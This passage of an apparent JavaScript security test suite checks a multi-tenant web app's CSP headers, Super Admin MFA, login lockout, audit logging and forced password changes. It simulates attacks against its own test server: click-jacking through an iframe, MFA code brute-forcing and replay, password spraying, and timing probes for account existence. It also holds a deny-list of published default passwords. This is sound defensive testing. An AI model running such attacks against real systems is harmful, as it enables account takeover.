  const need = ["content-security-policy", "x-frame-options", "strict-transport-security", "referrer-policy", "x-content-type-options", "permissions-policy"];
  for (const [name, r] of Object.entries(samples)) {
    const missing = need.filter((h) => !r.headers.get(h));
    t.check(A, `${name}: all six security headers present, no X-Powered-By`, missing.length === 0 && !r.headers.get("x-powered-by"), `HTTP ${r.status}; missing: ${missing.join(", ") || "none"}`);
  }
  const csp = samples["sign-in page"].headers.get("content-security-policy") ?? "";
  t.check(A, "CSP forbids other sites framing the app (click-jacking)", /frame-ancestors 'none'/.test(csp) && samples["sign-in page"].headers.get("x-frame-options") === "DENY");
  t.check(A, "CSP allows scripts, connections and form posts only to this site", /script-src 'self'/.test(csp) && /connect-src 'self'/.test(csp) && /form-action 'self'/.test(csp) && /object-src 'none'/.test(csp) && !/\*/.test(csp), csp);
  t.check(A, "production CSP does not allow eval", !/unsafe-eval/.test(csp));

  // the pages still work in a real browser with the policy switched on
  try {
    const { chromium } = createRequire(path.join(APP, "package.json"))("playwright");
    const browser = await chromium.launch();
    const ctx = await browser.newContext();
    const tok = /retentia_session=([0-9a-f]+)/.exec(admin.cookie)[1];
    await ctx.addCookies([{ name: "retentia_session", value: tok, url: base }, { name: "retentia_signed_in", value: "1", url: base }]);
    const p = await ctx.newPage();
    const violations = [];
    p.on("console", (m) => { if (/Content Security Policy|Refused to/i.test(m.text())) violations.push(m.text().slice(0, 160)); });
    p.on("pageerror", (e) => violations.push("page error: " + e.message.slice(0, 160)));
    const visited = [];
    for (const u of ["/w", "/w/accounts", "/w/admin/import", "/w/admin/scoring", "/w/admin/audit"]) {
      await p.goto(base + u, { waitUntil: "networkidle" });
      visited.push(`${u} ${await p.title()}`);
    }
    // interactive check: React is running (client-side navigation works)
    await p.goto(base + "/w/accounts", { waitUntil: "networkidle" });
    const hydrated = await p.evaluate(() => !!document.querySelector("a[href]") && typeof window !== "undefined" && !!(window).next);
    t.check(A, "app pages load in a real browser with no blocked scripts or styles", violations.length === 0, violations[0] ?? `${visited.length} pages, no violations`);
    t.check(A, "the app still runs its scripts (React hydrated)", hydrated);
    const framed = await browser.newPage();
    await framed.setContent(`<iframe id="f" src="${base}/login" width="600" height="400"></iframe>`);
    await framed.waitForTimeout(1500);
    const inside = await framed.frames().find((f) => f.url().includes("/login"))?.evaluate(() => document.body?.innerText?.length ?? 0).catch(() => 0) ?? 0;
    t.check(A, "a hostile page cannot show the sign-in page inside an iframe", !inside, inside ? `${inside} characters visible` : "blocked");
    await browser.close();
  } catch (e) { t.check(A, "browser CSP tests ran", false, e.message.slice(0, 200)); }
}

// ---------------------------------------------------------------- Super Admin multi-factor sign-in
async function mfaSuperAdmin(t, base, dbPath, S, rw) {
  const A = "MFA";
  const L = await import("./lib.mjs");
  rw((d) => d.prepare("DELETE FROM login_attempts").run());
  const pw = L.PASSWORDS.get(SA_EMAIL);
  const secret = L.MFA_SECRETS.get(SA_EMAIL);
  const row = q(dbPath, "SELECT mfa_enabled e, mfa_secret s FROM users WHERE is_super_admin = 1")[0];
  t.check(A, "the Super Admin had to set up an authenticator app at first sign-in (enrolled)", row.e === 1 && !!row.s && row.s === secret);
  const raw = await new Client(base).action("loginAction", [null, fd({ email: SA_EMAIL, password: pw })], { page: "/login" });
  t.check(A, "the right Super Admin password alone only leads to the code step", raw.result?.redirectTo === "/mfa", JSON.stringify(raw.result));
  const ck = raw.setCookie.map((x) => x.split(";")[0]).find((x) => x.startsWith("retentia_session="));
  const half = new Client(base, `${ck}; retentia_signed_in=1`);
  let g = await half.get("/platform");
  t.check(A, "without the code, the Platform Console redirects to the code step", g.status >= 300 && g.status < 400 && /\/mfa/.test(g.location ?? ""), `HTTP ${g.status} -> ${g.location}`);
  const before = q(dbPath, "SELECT COUNT(*) n FROM tenants")[0].n;
  await half.action("createTenantAction", [null, fd({ name: "No Code Co", admin_name: "x", admin_email: "x@nocode.demo" })], { page: "/platform" });
  t.check(A, "without the code, platform actions do nothing", q(dbPath, "SELECT COUNT(*) n FROM tenants")[0].n === before);
  for (const tn of [S.victim.tenantId]) {
    const r = await half.action("inspectTenantAction", [tn], { page: "/platform" });
    t.check(A, "without the code, 'inspect workspace' is refused", !/\/w/.test(r.redirect ?? "") && (await half.get("/w")).status !== 200, `redirect ${r.redirect}`);
  }
  g = await half.get("/mfa");
  t.check(A, "once set up, the key is never shown again", g.status === 200 && !/data-mfa-secret/.test(g.text) && !g.text.includes(secret), `HTTP ${g.status}`);
  const code = (c) => half.action("verifyMfaAction", [null, fd({ code: c })], { page: "/mfa" });
  let r = await code("000000");
  t.check(A, "a wrong code is refused", /not valid/.test(r.result?.error ?? ""), JSON.stringify(r.result));
  const usedStep = Math.floor(Date.now() / 30000) - 0;
  const prevUsed = q(dbPath, "SELECT mfa_last_step s FROM users WHERE is_super_admin = 1")[0].s;
  r = await code(L.totp(secret, prevUsed * 30000 + 1000).code);
  t.check(A, "a code that was already used cannot be used again (replay)", /not valid/.test(r.result?.error ?? ""), JSON.stringify(r.result));
  const lastUsed = q(dbPath, "SELECT mfa_last_step s FROM users WHERE is_super_admin = 1")[0].s;
  { const w = lastUsed * 30000 - Date.now() + 200; if (w > 0) await new Promise((res) => setTimeout(res, w)); } // next unused code must be within one window
  const good = L.totp(secret, Date.now(), lastUsed);
  r = await code(good.code);
  t.check(A, "the current code from the app completes sign-in", r.result?.redirectTo === "/platform" && (await half.get("/platform")).status === 200, JSON.stringify(r.result));
  L.MFA_USED.set(SA_EMAIL, good.step);

  // brute force on codes: 5 wrong codes lock the account and end the half-signed-in session
  rw((d) => d.prepare("DELETE FROM login_attempts").run());
  const raw2 = await new Client(base).action("loginAction", [null, fd({ email: SA_EMAIL, password: pw })], { page: "/login" });
  const half2 = new Client(base, `${raw2.setCookie.map((x) => x.split(";")[0]).find((x) => x.startsWith("retentia_session="))}; retentia_signed_in=1`);
  let last;
  for (let i = 0; i < 5; i++) last = await half2.action("verifyMfaAction", [null, fd({ code: String(111111 + i) })], { page: "/mfa" });
  t.check(A, "5 wrong codes lock Super Admin sign-in for 15 minutes", /paused for 15 minutes/.test(last.result?.error ?? ""), JSON.stringify(last.result));
  t.check(A, "...and end that half-finished session", (await half2.get("/mfa")).status !== 200);
  rw((d) => d.prepare("DELETE FROM login_attempts").run());

  const audit = q(dbPath, "SELECT action FROM audit_log WHERE actor_email = ? AND action LIKE 'auth.mfa.%'", SA_EMAIL).map((x) => x.action);
  t.check(A, "set-up, good and bad codes are all in the Platform Audit Log", ["auth.mfa.enrolled", "auth.mfa.success", "auth.mfa.failure"].every((a) => audit.includes(a)), [...new Set(audit)].join(", "));
  const adm = await new Client(base).action("loginAction", [null, fd({ email: S.victim.emails.csm1, password: L.PASSWORDS.get(S.victim.emails.csm1) ?? PW })], { page: "/login" });
  t.check(A, "company users are not asked for a code (Super Admin only, as requested)", adm.result?.redirectTo === "/w", JSON.stringify(adm.result));

  // recovery from a lost phone: server-console script, on a copy of this database
  const copy = freshDbPath("mfa-reset");
  { const d = new Database(dbPath); await d.backup(copy); d.close(); }
  const { execFileSync } = await import("node:child_process");
  const out = execFileSync(process.execPath, [path.join(APP, "scripts", "reset-superadmin-mfa.mjs")], { cwd: APP, env: { ...process.env, RETENTIA_DB_PATH: copy }, encoding: "utf8" });
  const after = q(copy, "SELECT mfa_enabled e, mfa_secret s FROM users WHERE is_super_admin = 1")[0];
  t.check(A, "a lost authenticator can be reset only from the server console (scripts/reset-superadmin-mfa.mjs)", after.e === 0 && after.s === null, out.trim());
}

// ---------------------------------------------------------------- C2: rate limit, lockout, sign-in audit log
async function c2SignIn(t, base, dbPath, S, rw) {
  const A = "C2 sign-in";
  const V = S.victim, X = S.attacker;
  const clear = () => rw((d) => d.prepare("DELETE FROM login_attempts").run());
  clear();
  const login = (email, password, ip = "198.51.100.7") =>
    new Client(base).action("loginAction", [null, fd({ email, password })], { page: "/login", headers: { "X-Forwarded-For": ip, "User-Agent": "RetentiaSecurityTest/1.0" } });
  const target = V.emails.csm2;
  const real = (await import("./lib.mjs")).PASSWORDS.get(target) ?? PW;
  const answers = [];
  for (let i = 1; i <= 6; i++) answers.push((await login(target, `Wrong@${i}xyz`)).result?.error ?? "");
  t.check(A, "the first 4 wrong passwords get the normal message", answers.slice(0, 4).every((e) => /Invalid email or password/.test(e)), answers[0]);
  t.check(A, "the 5th wrong password locks the e-mail for 15 minutes", /paused for 15 minutes/.test(answers[4]) && /paused/.test(answers[5]), answers[4]);
  let r = await login(target, real);
  t.check(A, "while locked, even the right password is refused (guessing is pointless)", !r.result?.redirectTo && /paused/.test(r.result?.error ?? ""), JSON.stringify(r.result));
  r = await login(V.emails.csm1, (await import("./lib.mjs")).PASSWORDS.get(V.emails.csm1) ?? PW);
  t.check(A, "other users from the same address can still sign in (lock is per e-mail)", !!r.result?.redirectTo, JSON.stringify(r.result));
  const lockRow = q(dbPath, "SELECT locked_until FROM login_attempts WHERE key = ?", `email:${target}`)[0];
  const mins = lockRow ? (Date.parse(lockRow.locked_until) - Date.now()) / 60000 : 0;
  t.check(A, "the lock is temporary (about 15 minutes) and survives a restart (stored in the database)", mins > 14 && mins <= 15, `${mins.toFixed(1)} minutes left`);
  rw((d) => d.prepare("UPDATE login_attempts SET locked_until = ? WHERE key = ?").run(new Date(Date.now() - 1000).toISOString(), `email:${target}`));
  r = await login(target, real);
  t.check(A, "after the lock expires, the right password works again", !!r.result?.redirectTo, JSON.stringify(r.result));
  t.check(A, "a successful sign-in resets the e-mail's failure count", q(dbPath, "SELECT 1 FROM login_attempts WHERE key = ?", `email:${target}`).length === 0);

  const ghost = "nobody.here@brightwave.demo";
  const ghostAnswers = [];
  for (let i = 1; i <= 5; i++) ghostAnswers.push((await login(ghost, `Wrong@${i}xyz`, "198.51.100.8")).result?.error ?? "");
  t.check(A, "unknown e-mails lock the same way (no way to tell real accounts apart)", /paused/.test(ghostAnswers[4]), ghostAnswers[4]);
  clear();
  const bot = "203.0.113.66";
  let botAnswer = "";
  for (let i = 0; i < 20; i++) botAnswer = (await login(`spray${i}@example.com`, "Spring@2026x", bot)).result?.error ?? "";
  r = await login(V.emails.csm1, (await import("./lib.mjs")).PASSWORDS.get(V.emails.csm1) ?? PW, bot);
  t.check(A, "password spraying: 20 failures from one address block that address for every e-mail", /paused/.test(botAnswer) && !r.result?.redirectTo, botAnswer);
  r = await login(V.emails.csm1, (await import("./lib.mjs")).PASSWORDS.get(V.emails.csm1) ?? PW, "198.51.100.9");
  t.check(A, "the same user from a different address is not affected by the blocked address", !!r.result?.redirectTo, JSON.stringify(r.result));
  clear();

  // timing: unknown e-mails cost the same as real ones
  // medians of 11 tries each; without the dummy check an unknown e-mail answers a whole bcrypt (~100 ms) faster
  const exT = [], nxT = [];
  for (let i = 0; i < 11; i++) {
    clear(); let s = performance.now(); await login(V.emails.admin, "Wrong@123xyz", `198.51.100.${20 + i}`); exT.push(performance.now() - s);
    clear(); s = performance.now(); await login(`nobody${i}@brightwave.demo`, "Wrong@123xyz", `198.51.100.${40 + i}`); nxT.push(performance.now() - s);
  }
  clear();
  const med = (a) => a.sort((x, y) => x - y)[a.length >> 1];
  const ex = med(exT), nx = med(nxT);
  t.check(A, "response time does not reveal whether an e-mail has an account", Math.abs(ex - nx) < 40, `median: registered ${ex.toFixed(0)} ms vs unknown ${nx.toFixed(0)} ms`);

  // audit log: success, failure, IP, browser, time
  const rows = q(dbPath, "SELECT scope, tenant_id, actor_email, action, details, created_at FROM audit_log WHERE action LIKE 'auth.login.%' AND details LIKE '%RetentiaSecurityTest%' ORDER BY id");
  const ok = rows.find((x) => x.action === "auth.login.success" && x.actor_email === target);
  const bad = rows.find((x) => x.action === "auth.login.failure" && x.actor_email === target);
  const locked = rows.find((x) => x.action === "auth.login.locked" && x.actor_email === target);
  const det = (x) => (x ? JSON.parse(x.details) : {});
  t.check(A, "successful sign-ins are logged with IP, browser and time", !!ok && det(ok).ip === "198.51.100.7" && /RetentiaSecurityTest/.test(det(ok).browser) && !!ok.created_at, ok ? `${ok.created_at} ${ok.details}` : "none");
  t.check(A, "failed sign-ins are logged with the reason and IP", !!bad && det(bad).reason === "wrong password" && det(bad).ip === "198.51.100.7", bad?.details ?? "none");
  t.check(A, "lockouts are logged", !!locked, locked?.details ?? "none");
  t.check(A, "a company user's sign-ins go to their own company's log", ok?.scope === "company" && ok?.tenant_id === V.tenantId, `${ok?.scope} tenant ${ok?.tenant_id}`);
  t.check(A, "failures for unknown e-mails go to the platform log only", rows.filter((x) => x.actor_email === ghost).every((x) => x.scope === "platform" && x.tenant_id === null), `${rows.filter((x) => x.actor_email === ghost).length} entries`);
  const vAdmin = await Client.login(base, V.emails.admin);
  const vLog = (await vAdmin.get("/w/admin/audit")).text;
  t.check(A, "the company admin sees their users' sign-ins in the Audit Log page", vLog.includes("auth.login.success") || /sign-in|login/i.test(vLog), `page ${vLog.length} bytes`);
  const xAdmin = await Client.login(base, X.emails.admin);
  const xLog = (await xAdmin.get("/w/admin/audit")).text;
  t.check(A, "another company's admin does not see them", !xLog.includes(target), "Brightwave e-mail not on Ironclad's audit page");
  const saLog = (await (await Client.login(base, SA_EMAIL)).get("/platform/audit")).text;
  t.check(A, "the Super Admin sees platform sign-in failures in the Platform Audit Log", saLog.includes(ghost), `page ${saLog.length} bytes`);
  void X;
}

// ---------------------------------------------------------------- C1: no published passwords; own password at first sign-in
async function c1Passwords(t, base, dbPath, V, rw) {
  const A = "C1 passwords";
  const sa = q(dbPath, "SELECT must_change_password m FROM users WHERE is_super_admin = 1")[0];
  const saFirst = q(dbPath, "SELECT COUNT(*) n FROM audit_log WHERE action = 'user.password.set_first' AND actor_email = ?", SA_EMAIL)[0].n;
  t.check(A, "the Super Admin created at first start had to choose a new password at first sign-in", sa && saFirst === 1, `password chosen at first sign-in: ${saFirst === 1 ? "yes" : "no"}`);

  const admin = await Client.login(base, V.emails.admin);
  const email = "first.login@brightwave.demo", given = "Given@2026xyz";
  let r = await admin.action("createUserAction", [null, fd({ name: "First Login", email, password: given })]);
  t.check(A, "a user created by an admin is flagged to choose their own password", q(dbPath, "SELECT must_change_password m FROM users WHERE email = ?", email)[0]?.m === 1, r.result?.ok ?? JSON.stringify(r.result));

  const raw = await new Client(base).action("loginAction", [null, fd({ email, password: given })], { page: "/login" });
  t.check(A, "first sign-in with the given password goes to 'Choose your password', not the app", raw.result?.redirectTo === "/set-password", JSON.stringify(raw.result));
  const ck = raw.setCookie.map((x) => x.split(";")[0]).find((x) => x.startsWith("retentia_session="));
  const half = new Client(base, `${ck}; retentia_signed_in=1`, email);
  let g = await half.get("/w");
  t.check(A, "before choosing a password, workspace pages redirect to /set-password", g.status >= 300 && g.status < 400 && /set-password/.test(g.location ?? ""), `HTTP ${g.status} -> ${g.location}`);
  g = await half.get("/api/accounts/export");
  t.check(A, "before choosing a password, exports are refused", g.status === 401, `HTTP ${g.status}`);
  r = await half.action("saveAccountAction", [null, null, fd({ name: "Sneaky Co" })], { page: "/w/accounts" });
  t.check(A, "before choosing a password, actions do nothing", q(dbPath, "SELECT 1 FROM accounts WHERE name = 'Sneaky Co'").length === 0, `HTTP ${r.status}`);
  g = await half.get("/set-password");
  t.check(A, "the 'Choose your password' page is shown", g.status === 200 && /Choose your password/.test(g.text), `HTTP ${g.status}`);

  const other = await new Client(base).action("loginAction", [null, fd({ email, password: given })], { page: "/login" });
  const otherCk = other.setCookie.map((x) => x.split(";")[0]).find((x) => x.startsWith("retentia_session="));
  const set = (next, confirm = next) => half.action("setNewPasswordAction", [null, fd({ next, confirm })], { page: "/set-password" });
  r = await set("Mine@2027abc", "Mine@2027abd");
  t.check(A, "mismatched confirmation is refused", /do not match/.test(r.result?.error ?? ""), JSON.stringify(r.result));
  r = await set("weakpass");
  t.check(A, "a weak password is refused", !!r.result?.error && !r.result?.redirectTo, JSON.stringify(r.result));
  for (const pub of ["Demo@2026", "ChangeMe@2026"]) {
    r = await set(pub);
    t.check(A, `the published password ${pub.slice(0, 3)}… can never be chosen`, /published/.test(r.result?.error ?? ""), JSON.stringify(r.result));
  }
  r = await set(given);
  t.check(A, "re-using the password the admin gave is refused", /different/.test(r.result?.error ?? ""), JSON.stringify(r.result));
  r = await set("Mine@2027abc");
  t.check(A, "a good new password is accepted and opens the workspace", r.result?.redirectTo === "/w" && (await half.get("/w")).status === 200, JSON.stringify(r.result));
  t.check(A, "the flag is cleared and the given password no longer works",
    q(dbPath, "SELECT must_change_password m FROM users WHERE email = ?", email)[0].m === 0 &&
    !(await new Client(base).action("loginAction", [null, fd({ email, password: given })], { page: "/login" })).result?.redirectTo);
  t.check(A, "other half-finished sessions of that user are closed", (await new Client(base, `${otherCk}; retentia_signed_in=1`).get("/set-password")).status !== 200);
  t.check(A, "choosing the password is written to the audit log", q(dbPath, "SELECT 1 FROM audit_log WHERE action = 'user.password.set_first' AND actor_email = ?", email).length === 1);

  const uid = q(dbPath, "SELECT id FROM users WHERE email = ?", email)[0].id;
  r = await admin.action("resetUserPasswordAction", [uid, null]);
  const temp = /: (\S+)$/.exec(r.result?.ok ?? "")?.[1];
  const afterReset = await new Client(base).action("loginAction", [null, fd({ email, password: temp })], { page: "/login" });
  t.check(A, "after an admin reset, the temporary password only leads to 'Choose your password'", afterReset.result?.redirectTo === "/set-password", JSON.stringify(afterReset.result));
  const own = await Client.login(base, V.emails.csm1);
  r = await own.action("changeOwnPasswordAction", [null, fd({ current: (await import("./lib.mjs")).PASSWORDS.get(V.emails.csm1) ?? PW, next: "Demo@2026" })]);
  t.check(A, "a published password is refused when changing your own password too", /published/.test(r.result?.error ?? ""), JSON.stringify(r.result));

  // the one-off sweep: start a copy of this database where one account still uses a published password
  const copy = freshDbPath("c1-sweep");
  { const d = new Database(dbPath); await d.backup(copy); d.close(); }
  { const d = new Database(copy); d.prepare("UPDATE users SET password_hash = ?, must_change_password = 0 WHERE email = ?").run(bcrypt.hashSync("Demo@2026", 10), V.emails.csm2); d.prepare("DELETE FROM app_meta").run(); d.close(); }
  const srv = await startServer(copy, Number(new URL(base).port) + 7);
  try {
    await new Client(srv.base).get("/login");
    const pubLogin = await new Client(srv.base).action("loginAction", [null, fd({ email: V.emails.csm2, password: "Demo@2026" })], { page: "/login" });
    const row = q(copy, "SELECT must_change_password m FROM users WHERE email = ?", V.emails.csm2)[0];
    const files = fs.readdirSync(path.dirname(copy)).filter((f) => f.startsWith("one-time-passwords-"));
    const listed = files.some((f) => fs.readFileSync(path.join(path.dirname(copy), f), "utf8").includes(V.emails.csm2));
    t.check(A, "at start-up, an account still on a published password is locked out of it (password replaced)", !pubLogin.result?.redirectTo && row.m === 1, JSON.stringify(pubLogin.result));
    t.check(A, "its one-time replacement is written to a private file beside the database, not the log", listed && !/Once-/.test(srv.log()), files.join(", "));
    for (const f of files) fs.rmSync(path.join(path.dirname(copy), f));
  } finally { await srv.stop(); }

  // nothing published left in docs, seed scripts or code
  const hits = [];
  const walk = (p) => { if (!fs.existsSync(p)) return; const st = fs.statSync(p);
    if (st.isDirectory()) { for (const f of fs.readdirSync(p)) if (!["node_modules", ".next", "data", "tests", ".git"].includes(f) && !f.startsWith(".demo") && !f.startsWith(".reel") && !f.startsWith(".backup")) walk(path.join(p, f)); }
    else if (/\.(m?[jt]sx?|cjs|md|sql|json|ps1)$/.test(p) && st.size < 2e6) fs.readFileSync(p, "utf8").split("\n").forEach((l, i) => { if (/ChangeMe@2026|Demo@2026/.test(l) && !/PUBLISHED_PASSWORDS/.test(l)) hits.push(`${path.relative(APP, p)}:${i + 1}`); }); };
  walk(APP);
  t.check(A, "no published password left in README, manuals, seed or demo scripts (only the deny-list)", hits.length === 0, hits.slice(0, 10).join(", ") || "none");
  const dbTs = fs.readFileSync(path.join(APP, "lib", "db.ts"), "utf8");
  const fixedFallback = /SUPERADMIN_PASSWORD\s*\|\|\s*(["'`])[^"'`]*\1\s*;/; // a constant default (a random one-time value is fine)
  t.check(A, "no built-in Super Admin password fallback in the code", !fixedFallback.test(dbTs) && !fixedFallback.test(fs.readFileSync(path.join(APP, "scripts", "init-db.mjs"), "utf8")) && !fixedFallback.test(fs.readFileSync(path.join(APP, "scripts", "seed-demo.mjs"), "utf8")));
  const live = (() => { try { const d = new Database(path.join(APP, "data", "retentia.db"), { readonly: true, fileMustExist: true }); const rows = d.prepare("SELECT email, password_hash h FROM users").all(); d.close(); return rows; } catch { return null; } })();
  if (live) {
    const still = live.filter((u) => ["ChangeMe@2026", "Demo@2026"].some((pw) => bcrypt.compareSync(pw, u.h)));
    t.check(A, "LIVE database (read-only): no account still signs in with a published password", still.length === 0, `${still.length} of ${live.length}`);
  }
}
